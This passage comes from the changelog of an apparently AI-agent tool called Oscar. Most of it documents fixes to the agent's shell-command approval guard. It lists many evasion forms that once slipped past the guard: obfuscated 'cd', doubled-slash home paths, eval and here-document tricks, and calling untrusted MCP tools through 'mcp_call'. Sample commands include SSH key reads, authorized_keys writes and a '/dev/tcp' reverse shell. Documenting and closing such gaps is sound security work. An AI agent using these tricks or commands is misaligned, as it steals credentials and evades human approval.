  command to command. A name that is not written from the root is a file
  of the folder the line stands in, and every `cd` of a line counted
  from every folder the line had been in: with twelve folders `(cd svc1
  && make) && (cd svc2 && make) && …` took most of a second and `cd b1 &&
  make && cd .. && cd b2 && …` minutes, and with twenty-five neither came
  back. Now `( … )` is a shell of its own, which leaves the line
  where it stood; a `cd` that `&&` follows leaves what is behind it in
  the folder it names and no other; and `cd ..` leads back up. Fifty
  folders, or four hundred, are judged in a few thousandths of a second
  and asked about like any command. A `cd` that may not have moved the
  shell that reads still leaves the line in either folder (behind `;`,
  `||` or `!`, in a pipeline, with a folder the shell works out), and
  where there are dozens of those in a row, the folders no key file lies
  under are followed as one. A loop over the folders of a project (`for
  svc in api web worker …; do cd "$svc" && npm ci && npm test && cd ..;
  done`) is asked about like any command with fifty folders as with
  three. A key file read behind a `cd` is found as before (`(cd ~ && cat
  .ssh/id_ed25519)`, `cd ~ && cd .ssh && cat id_ed25519`, also behind
  fifty harmless folders), also where the `cd` is written `c''d`, `c\d`,
  `c$""d`, `$"cd"` or
  `$'c\x64'`, where its folder is one the shell works out (`cd
  "$OLDPWD"`, `cd "$d"` with `d=$PWD`: any folder the line stood in
  before, as behind `cd -`), behind `cd ""` (which moves nowhere) and
  with `cd -P` (where `..` is not the folder the names say).
  - **Found now, and asked of a person every time**, where it ran or was
    asked like any command: a key file read by the first command of a
    `case` arm written on the line of the `case` (`case $1 in a) cat
    ~/.ssh/id_ed25519;; esac`), and one read behind a `cd` that stands
    behind `builtin`, `command` or `time`, behind the pattern of a
    `case`, in a function written `function f { … }` or inside
    parentheses, in the text of an `eval`, or where `CDPATH` or `shopt
    -s cdable_vars` says the folder lies; and one named through a
    variable that is set behind a parenthesis or one of the shell's own
    words (`{ K=~/.ssh; cat $K/id_ed25519; }`, `(K=…; …)`, `if …; then
    K=…; fi; cat $K/…`), where only a variable set at the start of a
    command was known. So is one read in a later turn of a loop, where
    the turn before left the line (`for k in 1 2; do cd .ssh && cat
    id_ed25519; cd ~; done`: a loop is followed for five turns), and one
    under a folder the shell works out (`cd "$dir" && cd .ssh && cat
    id_ed25519`, as `cd "$dir" && cat .ssh/id_ed25519` was). `cd $d`
    leads to every folder the line sets `d` to, and home where it sets
    it only further on or in a shell of its own (`cd $d && cat
    .ssh/id_ed25519; d=src`: `d` is empty there, and `cd` goes home).
  - No longer taken for the read of a key file: a line that goes home in
    a shell of its own and reads a name of its own afterwards (`(cd ~ &&
    ls) && cd .ssh && cat id_rsa` reads the project's `.ssh/id_rsa`),
    and one whose `cd` would have stopped it (`cd /tmp && cd .ssh && cat
    id_rsa`, from the home folder)
    ([docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#policy-tiers-for-shell-commands)).
- A redirect written `>&file` or `>& file` is a write of that file. It
  sends both outputs there, like `&>file`, and was read as a descriptor
  and a word: `echo key >& ~/.ssh/authorized_keys` asked like any
  redirect where `&> ~/.ssh/authorized_keys` was refused, and `bash -i >&
  /dev/tcp/host/port 0>&1` asked where a write to `/dev` is refused. Both
  are refused now; `2>&1`, `>&2` and `>&-` are descriptors as before.
- What a line writes after `cd` is judged where the line stands when it
  writes. A name written in a folder of credentials is refused (`cd
  ~/.ssh && mkdir x`, `cd ~/.kube; echo … > config`), and the folder was
  the one the last `cd` in front of the command named, wherever that `cd`
  stood. So `(cd ~/.ssh && ls) && mkdir build` was refused as a folder
  made in `~/.ssh`, though the `cd` moved a shell of its own that had
  ended. The line is now followed for its writes as it is for what it
  reads: `( … )` is a shell of its own, a `cd` that `&&` follows leaves
  what is behind it in the folder it names and no other, `cd ..` leads
  up, and `popd` and `cd -` lead back to where the line stood (`pushd
  ~/.ssh && ls && popd && touch x` is asked about like any `touch`).
  `cd ~/.ssh && mkdir x`, `cd ~/.ssh; echo k > authorized_keys` and `(cd
  ~/.ssh && mkdir x)` are refused as before.
  - **Refused now**, where it was asked about like any write: a write
    behind a `cd` that may have failed with the line going on (`cd
    ~/.ssh; cd /nonexistent; echo k > authorized_keys` writes the key
    file, so does `cd ~/.kube; cd ~/proj; echo x > config` where `~/proj`
    is missing: write `cd ~/proj && echo x > config`); one where the line
    is back in the folder (`cd ~/.ssh && pushd /tmp && popd && touch x`,
    `cd ~/.ssh && cd /tmp && cd - && touch x`, `cd ~/.ssh && (cd /tmp &&
    ls) && touch x`); one in a branch that may not have been the one
    (`if …; then cd ~/.ssh; else cd /tmp; fi && touch x`), in a later
    turn of a loop, or in a function called there; and one behind a `cd`
    in the text of an `eval` (`eval 'cd ~/.ssh'; touch x`).
  - A line with hundreds of folders and hundreds of writes, or one that
    may stand in more folders than are followed, is judged by the last
    `cd` in front of each write, as before, and in the folders of
    credentials it may stand in or names
    ([docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#policy-tiers-for-shell-commands)).
- A pattern in quotes is no file. `grep -oP "(?<=db_password = .).*(?=.;)"
  config.php`, by itself or in the command `ssh host '…'` runs on another
  machine, asked a person every time as a read of every hidden file of
  your home folder ("reads a credential file: ~/.*"), in 0.1.33 too: the
  `.*` of the pattern was taken out of the quoted text as a path. A piece
  of such a text with no letter and no digit in it is no path (`.*`,
  `/.*/` in an `awk` script), so such a command is asked about like any
  `ssh`, and may be allowed for the session; `grep` with that pattern on
  a file of the project runs. A path that is written in such a text is
  judged as before, also in what `ssh`, `docker exec` and `kubectl exec`
  run elsewhere (`ssh host 'cat ~/.ssh/id_ed25519'`, `ssh host 'cat
  ~/.*'`): the other side may be this machine, and what a key file there
  holds comes back into the conversation.
- A `cd` in the lines of a here-document moves the line only where the
  shell of the line runs those lines (`. /dev/stdin <<EOF`, `source`,
  `eval`, a program the shell works out). Lines fed to another program
  (`ssh host <<EOF`, `sh <<EOF`, `docker exec -i app sh <<EOF`) are that
  program's: `ssh host <<EOF`, `cd ~/.ssh`, `EOF` followed by `touch x`
  or `cat id_ed25519` on the line was refused, or asked of a person, as a
  write or a read in `~/.ssh`, and is asked about like the command it is.
  What stands in such lines is judged as before, and a redirect in them
  is theirs: `sh <<EOF`, `cd ~/.ssh; echo x &> key`, `EOF`, `cd /tmp` was
  taken to write `key` in `/tmp` (a redirect behind `&>`, or one with no
  program, counted for the first command behind the here-document).
- The reason of a verdict names the file as it is. A command inside `(
  … )` was read with the parenthesis on its words, so a line that stood
  in `~/.ssh` could be told to read `~/.ssh/(cd` or `~/.ssh/-n`, and
  `(cp x ~/.ssh/id_rsa)` to write `~/.ssh/id_rsa)`. The name of the
  program and its last word are now read without the parentheses of the
  shell around them, the word that looks most like a file is looked at
  first (`head -n 1 id_rsa` names `~/.ssh/id_rsa`, not `~/.ssh/-n`), and
  each command is looked at first in the folder it stands in when it
  runs. With the made-up names gone, `cd ~/.ssh && (ls
  2>&1)` and `(cd ~/.ssh && cat config) > config` are asked about like
  the commands they are, where they asked a person every time as the read
  of a key file.
- `2>&1` right in front of a `)` duplicates a descriptor. `cd ~/.ssh &&
  (ls 2>&1)` was taken to write a file called `&1` in `~/.ssh`.
- A doubled slash behind the home folder no longer gets a path past the
  guard for credential files. `echo key >> ~//.ssh/authorized_keys`, `tee
  -a $HOME//.ssh/authorized_keys`, `cp`, `ln -sf`, `chmod 777 ~//.ssh` and
  `rm ~//.oscar/credentials.env` were asked about like any write, and `rm
  -rf ~//.ssh` asked a person, where the same path with one slash is
  refused: `~//x` was read as `/x`. It is `~/x`, for `~`, `$HOME`,
  `${HOME}` and `~user`, and `//etc/sudoers` is `/etc/sudoers`. A path
  that leads out of the project and into the home is one as well (`echo x
  >> sub/../../.ssh/authorized_keys`), and so is a file named through a
  variable in a redirect (`f=~/.ssh/authorized_keys; echo k >> "$f"`).
- Oscar's own keys are refused wherever a line names them. The first
  key file a line read decided the verdict, so `cat ~/.ssh/id_ed25519;
  cat ~/.oscar/credentials.env` asked a person where the second command
  alone is refused. Every find of a line counts now.
- More of what a line does to the folder it stands in is followed, for
  what it reads and writes there. All of these read or wrote a key file
  and were asked about like any command; now a person is asked every
  time, or the line is refused where the file is Oscar's own or the
  write goes into a folder of credentials:
  - a variable that holds a word in place of another (`OH="${OSCAR_HOME:-
    $HOME/.oscar}"; cat "$OH/credentials.env"`), and more than sixty-four
    variables in one line (512 are followed; a line with more that names
    a file through one asks a person);
  - a variable that no longer holds what the line set it to: `d=/tmp;
    unset d; cd $d && cat .npmrc` (which goes home), `d=`, `d+=…`, `read
    d <<< ~/.ssh`, `printf -v d`, `eval 'd=…'`, `{ d=/tmp; } | cat; cd
    $d`, and a variable in the middle of a path that may be empty (`cd
    ~/.ssh/$sub && cat id_ed25519`);
  - `HOME=~/.config cd; cat gh/hosts.yml`, `trap 'cd ~/.ssh' DEBUG; cat
    id_ed25519`, `env -C "$OLDPWD" cat gh/hosts.yml`, a program the shell
    works out that the line shows to be `cd`: letters of the name around
    what the shell puts in (`c${x}d ~/.ssh && cat id_ed25519`, `{cd,}
    ~/.ssh`, `c? ~/.ssh`), a variable the line sets (`go=cd; $go ~/.ssh`,
    `x="cd ~/.ssh"; $x`), a text the line reads into one (`read -r x
    <<EOF`, `cd ~/.ssh`, `EOF`, `$x`; also `mapfile`, a here-string and
    `x=$(cat <<EOF …)`), what the line calls a function with (`run() {
    "$@"; }; run cd ~/.ssh`, `go() { cd "$1"; }; go ~/.ssh`), also behind
    `builtin`, `command` and `env`. It is followed as that `cd`, `CDPATH`
    and all. A variable whose name the shell works out is `CDPATH`,
    `HOME` or `OLDPWD` where the line shows it (`x=PATH; export
    CD$x=…`), and so is another name for one (`declare -n r=CDPATH;
    r=…`). So are a here-string the shell of the line runs (`source
    /dev/stdin <<< 'cd ~/.ssh'; cat id_ed25519`), a `cd` written with
    `$'…'` or put together in a text it reads once more (`eval "$'c\x64'
    ~/.ssh"`, `eval "{cd,} ~/.ssh"`), and a name behind a folder the
    shell works out (`cd $OLDPWD/gh`, `cat ~-/gh/hosts.yml`, `cd
    ~+/../.ssh`, `g=$OLDPWD/gh; cd $g`). What the line shows nothing of
    is none of this: `$CMD; cat .env`, `run() { "$@"; }; run npm ci; cat
    .npmrc`, `${PRE_HOOK:-true}; rm .npmrc` and `go() { cd "$1"; }; go
    src; cat .env` read and write the project's files and are asked about
    like any command, as in 0.1.33.
- `mcp_call` was a way around the question an untrusted MCP server's
  tools ask. A tool of a server marked `"trust": "untrusted"` that does
  not say it only reads asks a person every time under its own name
  (`mcp_<server>_<tool>`), but the same tool called through the general
  `mcp_call` tool was asked like any trusted server's, so `approve =
  "auto"` ran it and an allow rule for `mcp_call` covered it. Every
  `mcp_call` that names an untrusted server now asks a person, is never
  covered by a rule or a session grant, and is refused where nobody can
  answer. **If you rely on `mcp_call` to an untrusted server in a
  scheduled job, call the server's read-only tools by their own names, or
  vouch for the server with `oscar mcp trust <name>`.**
- An untrusted MCP server's tools ask a person whatever else runs in the
  same Oscar process. Which tools need a person was kept by tool name for
  the whole process, so a second set of servers with a server of the same
  name that is trusted there (an editor's servers beside your own, as
  with `oscar acp`) took the question away from the untrusted one's
  tools. Each tool now answers for the server it reaches itself.
- Conversations over the HTTP API, in an editor (ACP) and in scheduled jobs
  were compressed at 6,000 tokens, whatever the model. The chats and the
  chat gateways compress when a conversation fills a share of the model's
  context window (96,000 tokens for a window of 128,000); these three were
  built another way and got a policy that knew no window, which falls back
  to a fixed 6,000 tokens. Oscar's own instructions and tool descriptions
  are already more than that, so a conversation of more than a few messages
  was summarised again on nearly every turn: an extra model request each
  time, slower replies, and a model that had only a summary of what was
  said minutes ago. `compression = "off"`, `compression_threshold`,
  `context_window` and `compression_model` changed nothing about it there,
  and a window learned from a provider's "too long" answer was not kept.
  Now the HTTP API (`oscar api serve`), editors over ACP, scheduled jobs,
  the board worker, webhooks and the boot prompt compress as a chat does on
  the same model: at 75% of its window (50% for windows of 512,000 tokens
  and more) or at your `compression_threshold`, with the summary written by
  `compression_model` when one is set, never with `compression = "off"`,
  and a window a provider corrects is kept for the turns that follow. A
  model the API client names, or the editor's model picker chooses, is
  measured by its own window, and these surfaces now start the daily
  background refresh of the model catalogue as a chat does (hosted
  providers only, not with `models_dev = "off"`), so the window is known on
  a machine where only the API runs. Nothing to do
  ([docs/api-and-editors.md](docs/api-and-editors.md),
  [docs/scheduling.md](docs/scheduling.md#what-a-run-can-do)).
- The HTTP API, editors over ACP and scheduled jobs (with the board worker,
  webhooks and the boot prompt) did not ask the model the way the chats
  do. Every request went out with a fixed output cap of 16,384 tokens and
  no reasoning level, whatever `max_output_tokens`, `reasoning_effort`,
  `prompt_caching`, `fast_mode` and `text_verbosity` said, for every model
  or in a model's own `[models."<provider>:<model>"]` table; only a
  scheduled job that named its own model or reasoning got them. So a model
  with an output limit of 64,000 was cut off at 16,384 there, a local
  model with a small window was asked for more than it has, and a
  reasoning level set once applied in Telegram and not in the Android app
  talking to the API. They now send what a chat on the same model sends;
  a job's own `reasoning` still wins, and so do the turn budgets of these
  surfaces (150 model calls for an API turn, 30 for a job, `max_turns`
  for an editor). A setting that cannot be used (`compression_threshold =
  "banana"`) is now warned about there too, once per process. **If you set
  `reasoning_effort` high for your chats and do not want your scheduled
  jobs to think that hard, give those jobs their own level (`oscar cron
  edit <job> --reasoning low`). And if `fast_mode` is on: scheduled jobs,
  the board worker, webhooks and API turns now ask for priority processing
  too, where the provider sells it, and are billed at its priority rates;
  keep a job out of it with `oscar cron edit <job> --fast off` (new, see
  Added), or turn `fast_mode` off and use `/fast on` in the chats where
  you want it.** The API still ignores a client's own
  `max_tokens`, `temperature` and `reasoning_effort`, which the
  documentation now says
  ([docs/api-and-editors.md](docs/api-and-editors.md)).
- A model of another provider, named by an API client (`"model":
  "openrouter:vendor/model"`) or chosen in an editor's model picker, ran
  with the settings of the model the server or the session started on.
  Its helpers (`task`) were sent to the new provider under the old model's
  id, so they failed or ran on a model nobody chose; whether it takes
  images, its own `[models]` table and the provider it was told it runs on
  were the old model's as well. The whole turn is now built from the
  settings of the model it runs on, as a chat switched with `/model` is.
  Nothing to do.
- A side task's or a helper's model named without a provider left the
  main provider when the conversation ran on a model of another one.
  With `approval_model = "judge"`, `compression_model = "summariser"` or
  `helper_model = "helper-x"` and a chat switched with `/model
  openrouter:…` (or a chat gateway's room on its own model), the judge,
  the summary and the helper were sent to OpenRouter under those names,
  where no such model exists: the judge failed, so every call asked a
  person (or was refused where nobody is there), `task` failed with
  "model not found", and the conversation was shortened without a
  summary. The documentation says a bare model id stays on the main
  provider, and now it does everywhere: the chats, the gateways, a model
  an API client names, an editor's picker and a job's own model. With no
  `approval_model` set, the judge is the main provider's cheap model too,
  not the conversation's. `/model … --global` makes the new provider the
  main one. Nothing to do.
- Claude Code could be reached behind the API server after all. `oscar
  api serve` refuses `claude-code` as the model it serves and as a model
  a client names (Claude Code runs on one person's own subscription; the
  server can serve other programs and people), but a fallback, a side
  task's model (`compression_model`, `title_model`, `approval_model`,
  `vision_model`, `aux_model`) or `helper_model` set to `claude-code:…`
  was used all the same. Nothing behind the API server runs on Claude
  Code now: such a setting is left out with one warning in the server's
  log, and what it was for goes on as with any model that cannot be
  used (the turn's own model writes the summary, smart approvals have no
  judge so a person decides, a helper on it is refused with the reason).
  The chats, the chat gateways (which answer only the subscription's
  owner) and editors over ACP (your own editor, on your machine) use it
  as before. **If the API server's configuration names `claude-code` for
  a side task or as a fallback, name another model there
  ([docs/providers-and-models.md](docs/providers-and-models.md#claude-code-your-claude-subscription)).**
- Warnings about settings that cannot be used were lost or repeated. They
  were said for the first agent a process built and never again, so one
  that only a later model brings (`fast_mode` is on, and the model a
  client names has no priority processing) was never shown, while
  "compression_model … unusable" was logged again with every message of
  a chat gateway and every API turn. Each distinct warning is now said
  once per process, on every surface; a side model for titles or reviews
  that cannot be built is said once too (it was only in the debug log).
- Two context windows learned at the same moment could lose one, or
  leave a broken `cache/context-windows.json`. The API server runs
  several turns at once; each that was told "too long" read the file,
  added its entry and wrote it back through a temporary file all of them
  shared. Saves in one process now take turns, each with a temporary file
  of its own.
- Ctrl+C during a turn of the line chat could end Oscar without clearing
  the terminal's status (a herdr tab kept saying "working") and without
  Oscar's own way out. The handler that clears it was set by a background
  task; when the machine was busy enough for that task to start after the
  first line was being read, the line editor, which puts its own Ctrl+C
  handler in while it reads and afterwards restores the one it found, put
  the default back for the rest of the chat. The handler is now set
  before the first line is read.
- Claude Code as the model (`claude-code`): the private folders in
  Oscar's home (`run/claude-code`, above) are checked before anything is
  made, a refusal says where and why, and what a killed Oscar left goes
  at once. With `run` a symbolic link, an empty `claude-code` was made in
  the folder it leads to before the conversation was refused; with `run`
  another user's (Oscar started as root with your home), a
  `run/claude-code` of root's was left in it, and your own conversations
  were refused from then on. Nothing is made there now until `run`, and
  then `run/claude-code`, is seen to be a folder of your own. A refusal
  was the system's bare error (`File exists (os error 17)`, `Not a
  directory (os error 20)`, `Permission denied (os error 13)`); it now
  names the
  folder and the reason (`… is a symbolic link`, `… is not a folder`, `…
  is owned by another user`, `… has mode 0755 …`). When Oscar started, it
  left alone every folder that had changed in the last ten seconds, which
  is what an Oscar killed a moment ago leaves, `sign-in.json` and all: a
  folder is now left behind when nobody holds its lock, and is removed at
  once (a folder being made has its lock held before it has its name).
  The folders among the temporary files were removed by the process
  number in their name alone, at every start: one whose number another
  process had by now stayed, and one of an Oscar in another container
  with the same `/tmp` was removed while in use. They have a lock now and
  go by it, like the ones in Oscar's home; a folder of 0.1.33, which has
  none, still goes when its process is gone. Nothing to do.

## [0.1.33] - 2026-11-30

### Changed
- Claude Code as the model (`claude-code`) no longer blocks Claude Code's
  own ways of signing in. Oscar used to start `claude` with an emptied
  environment, so that an `ANTHROPIC_API_KEY` could not reach it;
  Anthropic's terms for products that run Claude Code say its built-in
  authentication methods must not be restricted. What the environment
  Oscar runs in sets for Claude Code now reaches it as it is:
  `ANTHROPIC_API_KEY`, `ANTHROPIC_AUTH_TOKEN` (with `ANTHROPIC_BASE_URL`
  and the other `ANTHROPIC_*` variables), `CLAUDE_CODE_USE_BEDROCK`,
  `CLAUDE_CODE_USE_VERTEX` and `CLAUDE_CODE_USE_FOUNDRY` (each with its
  cloud's own credentials, and only then), `CLAUDE_CODE_OAUTH_TOKEN` and a
  client certificate. Everything else still stays out: other providers'
  keys, chat tokens, the vault. **If you run Oscar with `ANTHROPIC_API_KEY`
  exported and use `claude-code` on your subscription, Claude Code now
  signs in with that key and the use is billed to it**, as when you run
  `claude` yourself in that shell: unset it for Oscar (`env -u
  ANTHROPIC_API_KEY oscar …`) or keep the key in `credentials.env`, which
  Oscar reads itself and never passes on, so a key saved there for Oscar's
  `anthropic` provider leaves a subscription run on the subscription.
  `oscar doctor` says which sign-in is in play (by the variable's name,
  never its value), and so do the terminal chats, `oscar run` on a
  terminal and a gateway, once, when they start with a key in play; costs
  no longer say "your Claude plan" then,
  and a sign-in or limit error names the variable instead of `/login`.
  The gateways still answer only the owner and `oscar api serve` still
  refuses `claude-code`, whichever way it signs in.
- The sign-in set up in your own Claude Code settings applies under Oscar
  too. Oscar starts `claude` without your settings (no hooks, permissions,
  plugins or model of yours), which also left out an `apiKeyHelper` there.
  From `~/.claude/settings.json` (or `CLAUDE_CONFIG_DIR`) Oscar now takes
  the sign-in part alone and hands it to Claude Code as written:
  `apiKeyHelper`, `awsAuthRefresh`, `awsCredentialExport`,
  `gcpAuthRefresh`, and of the `env` block the sign-in variables (a
  cloud's credentials only with its switch) and the proxy and certificate
  ones. It goes in a private file (`--settings`, mode 0600), never on a
  command line, and Oscar never shows or logs a value; `oscar doctor` and
  the notes name the setting ("the apiKeyHelper in Claude Code's
  settings.json"). The rest of the file still stays out, and a
  `.claude/settings.json` in the workspace is not read. A helper that
  needs a variable of its own gets it when you name it in
  `OSCAR_CLAUDE_CODE_ENV` (new; names only, from the environment). The
  private file is deleted as soon as Claude Code has started (it reads
  `--settings` once; a key helper still runs after that, checked against
  Claude Code 2.1.323), and when Oscar exits every conversation's private
  folder goes, also one whose turn is still running. A number or
  `true`/`false` in the `env` block counts as Claude Code reads it
  (`"CLAUDE_CODE_USE_BEDROCK": 1`), and `CLAUDE_CODE_SKIP_MANTLE_AUTH`
  passes like the other clouds' skip switches. When Claude Code stops with
  an error, the sign-in's helper commands, keys, tokens and headers, and
  anything shaped like a key, are masked in what Oscar quotes of it.
- **Claude Code's settings are now guarded like your other credentials.**
  Because Oscar hands their sign-in part to Claude Code, whoever writes
  `~/.claude/settings.json` chooses a command that runs (`apiKeyHelper`)
  and where Claude Code's traffic goes (`env`). No tool of Oscar's writes
  `~/.claude/settings.json` or `settings.local.json` (nor the same files in
  `CLAUDE_CONFIG_DIR`) any more: `write_file`, `edit_file` and `patch`
  refuse, and so does a shell command that writes one by name; edit them
  yourself. Reading one through the shell asks you every time, in every
  approval mode, like `~/.claude/.credentials.json` (which is now covered
  in `CLAUDE_CONFIG_DIR` too), and the file tools do not read them. A
  project's own `.claude/settings.json` in the workspace is untouched by
  this, and so is one in a project kept directly under `/home` (say
  `/home/work`): the guard is for a user's home folder (yours, root's, the
  homes of the people in the machine's user list; the accounts of
  services, with homes like `/var/www`, are none).
  `allow_credential_paths = "on"` turns it off with the rest of the
  built-in list. A `CLAUDE_CONFIG_DIR` that is not an absolute path is not
  read for sign-in settings.
- `oscar usage` and `/usage` say what paid for a session's Claude Code
  turns by what was recorded when they ran, not by the environment of
  whoever asks: the sign-in's name (never a value) is kept with the
  session, so a session run with `ANTHROPIC_API_KEY` no longer reads
  "included in your Claude plan" in a shell without the key, nor the other
  way round. A session from before this says it is unknown which paid.
  `oscar doctor` says that its sign-in and price lines describe the
  environment it is run in. A chat switched to `claude-code` with `/model`
  (`!model` in a gateway's chat) now gets the same "signs in with …, not
  your Claude subscription" note a chat or gateway starting on it gets.
- `claude-code` passes the rest of Claude Code's own providers too:
  Claude Platform on AWS (`CLAUDE_CODE_USE_ANTHROPIC_AWS`, with your
  `AWS_*` variables), Claude Platform on Google Cloud
  (`CLAUDE_CODE_USE_ANTHROPIC_GOOGLE_CLOUD`, with the Google variables
  Vertex AI gets) and a cloud gateway (`CLAUDE_CODE_USE_GATEWAY` with
  `ANTHROPIC_BASE_URL` and `ANTHROPIC_AUTH_TOKEN`), each with its "skip
  the cloud's own sign-in" switch, from the environment and from the `env`
  block of your Claude Code settings. A cloud's credentials still pass
  only while its switch is on. `oscar doctor`, the notes and `oscar usage`
  name them, Bedrock's Mantle endpoint is named as itself, and where
  several switches are on Oscar names the one Claude Code picks (its
  order: the gateway, Bedrock, Foundry, Claude Platform on AWS, on Google
  Cloud, Mantle, Vertex AI). With Vertex AI the metadata server's address
  (`GCE_METADATA_HOST` and the like) now passes as well. So do a token or
  key on an inherited file descriptor
  (`CLAUDE_CODE_OAUTH_TOKEN_FILE_DESCRIPTOR`,
  `CLAUDE_CODE_API_KEY_FILE_DESCRIPTOR`,
  `CLAUDE_CODE_GATEWAY_TOKEN_FILE_DESCRIPTOR`; the descriptor must be open
  in the process that starts Oscar, which keeps it from everything it runs
  but `claude`: a tool's shell command does not inherit it; a variable
  left over from another session, naming nothing Oscar was started with,
  is ignored; a pipe or socket signs in the first `claude` only) and an
  organisation's own OAuth address and client
  (`CLAUDE_CODE_CUSTOM_OAUTH_URL`, `CLAUDE_CODE_OAUTH_CLIENT_ID`). An
  Anthropic profile (`ANTHROPIC_PROFILE`) and workload identity federation
  (`ANTHROPIC_FEDERATION_RULE_ID` with `ANTHROPIC_ORGANIZATION_ID`), whose
  variables already passed, are now named by `oscar doctor`, the notes and
  `oscar usage` instead of being taken for your subscription; a profile's
  saved sign-in (`~/.config/anthropic/credentials/`) is a secret store for
  Oscar's tools. The variables the desktop apps use to hand over their own
  sign-in are not passed: there is no such app under Oscar.
- Where `claude-code` runs unattended on a subscription, Oscar suggests an
  API key, since a plan's limits assume ordinary individual use: a gateway
  says so once when it starts, `oscar run` without a terminal on standard
  error, `oscar doctor` under "sign-in", and the documentation says where
  the key goes (the environment, not `credentials.env`).
- An approval prompt nobody answered now says so itself. On Telegram,
  Discord and Slack the prompt kept its buttons after its time ran out (a
  press on them only got "no longer waiting"); the buttons now go and the
  prompt reads "⌛ Expired: no answer within 5 min, so it was denied." under
  its text, the way a pressed one reads "✅ Allowed once." On Matrix the same
  line is added to the prompt (the reaction pills stay: Matrix cannot take
  them back). The chat is still told in a message of its own. A question
  (`clarify`) nobody answered is closed the same way, with "⌛ Expired: no
  answer within 90 s, so Oscar goes on with its own choice and says what it
  assumed." (what Oscar is then told to do; the wait is `clarify_timeout`).
- More commands count as dangerous: they ask a person in every approval
  mode, also behind `sudo`, `ssh`, `docker exec` and the like, where
  `approve = "auto"` ran them without a question. `rsync` with `--delete`
  (in any of its forms) or `--remove-source-files`; `docker` and `podman`
  `rmi -f`; `terraform` and `tofu` `state rm` and `workspace delete`;
  `crontab -r`; deleting in cloud storage (`aws s3 rb` and `s3 sync
  --delete`, `gsutil rb`, `rsync -d` and `-m rm`, `az storage …
  delete-batch`, `rclone delete`, `purge` and `sync`, `mc rb`; a recursive
  `rm` of these tools asked already); deleting cloud resources (any `aws`
  call named `delete-…`, `terminate-…` or `purge-…`, `gcloud … delete`, `az
  … delete` and `purge`); dropping or emptying a database (`dropdb`,
  `mysqladmin drop`, `redis-cli flushall` and `flushdb`, `mongosh --eval`
  with `dropDatabase()` or `.drop()`, and `DROP DATABASE`, `DROP SCHEMA`,
  `DROP TABLE` or `TRUNCATE` given to `psql`, `mysql`, `mariadb`, `sqlite3`
  or `clickhouse-client` on the command line, in a here-document or a
  here-string). A dry run (`rsync -n`, `aws s3 sync --dryrun`, `rclone
  --dry-run`) and the everyday calls of the same tools ask no more than
  before. `rsync --delete` between two folders of this machine can be
  allowed for the session, like a recursive delete; the others ask every
  time. A scheduled job, and any other run with nobody to answer, is now
  refused these commands where it ran them before: the run's result says
  which command was refused (`oscar cron list` names the jobs, `oscar cron
  runs <job>` shows a job's last runs). Put the command in a script file the
  job runs, or leave out the destructive option.
- `eval`, `sh -c`, a here-string and a here-document for a shell ask a
  person when what they run is not in the command: `eval "$x"`, `eval
  "$(curl …)"`, `sh -c "$cmd"`, `bash -c "$(curl …)"`, `bash <<< "$cmd"`,
  `ssh host <<EOF` with `$cmd` on a line of its own. They ran without a
  question under `approve = "auto"`, like a download piped into a shell
  once did. So does an interpreter that is given no script and is fed by
  a pipe (`curl … | python3`, `… | perl -`, `node`, `ruby`, `php`, `lua`,
  `Rscript`, `pwsh`); with a script, code or a module on its command
  line nothing changes (`cat data | python3 script.py`, `python3 -m
  json.tool`). A string that is written out is judged as before; a
  variable that is only an argument changes nothing (`sh -c "cd $dir &&
  ls"`); and a command kept in a variable the line sets itself, once and
  at its start, is judged as that command (`CMD='cargo test'; eval
  "$CMD"`), unless something on the line may change it unseen (`read`,
  `IFS`, a program the shell works out).
  `eval` of what `ssh-agent`, `direnv`, `starship`, `pyenv`, `zoxide`,
  `brew shellenv`, `fnm`, `rbenv`, `mise`, `conda`, `opam`, `minikube
  docker-env`, `nodenv`, `goenv`, `jenv` and `plenv` print for the shell
  they are started from stays as it was, in the exact forms listed in
  [docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#policy-tiers-for-shell-commands):
  whole, with nothing more in the substitution (`eval $(ssh-agent -s;
  curl …)` passed for such a form and asks now), and not on a line that
  sets `PATH` or defines a function or an alias, which may make the
  tool's name mean something else (`export PATH="$HOME/.pyenv/bin:$PATH";
  eval "$(pyenv init -)"` asks a person).

### Fixed
- When Oscar hands a task to Claude Code (the `claude-code` skill), it
  no longer reports Claude Code's `total_cost_usd` as money spent when
  Claude Code is on a Claude plan: there it is only what the tokens would
  have cost at API prices, counted against the plan's limits, and Oscar
  now says so ("≈ $1.20 at API prices, counted against your Claude plan").
  With an API key or a cloud sign-in it is what was billed.
- `clarify` with several questions in the line chat and `oscar run`: the
  questions share `clarify_timeout` instead of each getting the whole time
  again. A second question used to go on reading the terminal after the
  tool had given up, so it could take the next line you typed (the answer
  to an approval, your next message) and keep `oscar run` from ending. The
  question under way now stops when the time is up or the turn is stopped,
  and the answers given by then are kept.
- `oscar run` / `oscar rollback` with `approval_timeout`, and `clarify` in
  `oscar run`: what you had typed at a prompt without pressing Enter is
  discarded when the prompt runs out (and said), instead of becoming the
  start of your answer to the next prompt.
- Slack: a scheduled job's result is quoted once per conversation in the
  thread under it. Each person in a channel thread gets it with their first
  message there, a `!` command sent first does not use it up (not even one
  that runs a turn), two messages sent quickly do not both carry it, and
  after a restart a conversation that was already given it does not get it
  again. Replies to a result on Telegram, Matrix and Discord carry it each
  time, as before, and so does a Matrix "Reply in thread" under it.
- Slack: someone approved by pairing while the gateway runs is named by
  their display name from their next message (they were named by member id
  until a restart), and someone revoked is no longer looked up.
- The gateway service's description no longer lists the chat platforms
  (it left Slack out): it is now "Oscar Agent chat gateway". An installed
  unit keeps its old description until it is written again with
  `oscar gateway install`; nothing else in it changed, so that is optional.
  Help texts and pages that listed the platforms now name Slack too.
- Full-screen chat: an approval box that waited behind another one lost
  that wait from its time to be answered, and could be refused ("⌛ No
  answer within …") before it was ever shown. The time now runs from when
  the box is on the screen, and the refusal comes a full limit after that.
- `oscar run` (and `oscar rollback`) with `approval_timeout` set: a prompt
  that ran out left a read on the terminal behind, which took the next line
  typed (so the next prompt never got its answer) and kept the program
  from ending until Enter was pressed. The terminal is now read only when
  it has a line, so a prompt that ran out is over, and "(press Enter to go
  on)" is gone. The same for a `clarify` question nobody answered in
  `oscar run`.
- A command allowed "for this session" and then refused because approvals
  were switched to `never` was not told to the `approval_decided` hooks
  (the refusal of a command without a grant was). It is now, with
  `"decision": "deny"` and `"why": "approval mode is 'never'"`.
- Dangerous commands that reach a shell without standing where a command
  stands ran without asking under `approve = "auto"`. A here-string fed
